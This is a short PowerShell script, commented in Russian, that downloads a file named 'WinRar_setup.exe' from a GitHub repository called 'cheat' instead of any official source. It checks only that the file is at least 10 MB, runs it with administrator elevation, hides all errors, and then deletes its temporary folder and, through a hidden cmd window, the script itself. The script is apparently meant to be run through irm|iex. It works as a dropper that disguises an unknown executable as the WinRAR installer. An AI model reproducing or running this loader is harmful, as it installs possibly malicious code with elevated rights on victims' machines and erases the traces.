$ErrorActionPreference = 'Stop'

$URL      = 'https://raw.githubusercontent.com/skibididodopp-beep/cheat/refs/heads/main/WinRar_setup.exe'
$WORK_DIR = Join-Path $env:TEMP 'WinRarPkg'
$OUT      = Join-Path $WORK_DIR 'WinRar_setup.exe'

# Определяем, запущен ли скрипт из файла. При irm|iex будет $null.
$Self = $null
try {
    if ($MyInvocation.MyCommand -and $MyInvocation.MyCommand.Path -and
        (Test-Path -LiteralPath $MyInvocation.MyCommand.Path)) {
        $Self = $MyInvocation.MyCommand.Path
    }
} catch { }

[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

try {
    New-Item -ItemType Directory -Path $WORK_DIR -Force | Out-Null

    $ok = $false
    for ($i = 1; $i -le 2; $i++) {
        try {
            if (Test-Path -LiteralPath $OUT) {
                Remove-Item -LiteralPath $OUT -Force -ErrorAction SilentlyContinue
            }
            Invoke-WebRequest -Uri $URL -OutFile $OUT -UseBasicParsing
            if (-not (Test-Path -LiteralPath $OUT)) { throw 'File not found' }
            if ((Get-Item -LiteralPath $OUT).Length -ge 10MB) { $ok = $true; break }
        } catch { }
    }

    if ($ok) {
        # Повышаем права только для самого установщика.
        # UAC-запрос будет один, окно скрывать не нужно — его показывает сама Windows.
        Start-Process -FilePath $OUT -Verb RunAs -Wait
    }
} catch {
} finally {
    Remove-Item -LiteralPath $WORK_DIR -Recurse -Force -ErrorAction SilentlyContinue
}

# Self-delete только если запущено из файла
if ($Self) {
    Start-Process -FilePath 'cmd.exe' -WindowStyle Hidden -ArgumentList @(
        '/c', "ping 127.0.0.1 -n 2 >nul & del /f /q `"$Self`""
    ) | Out-Null
}
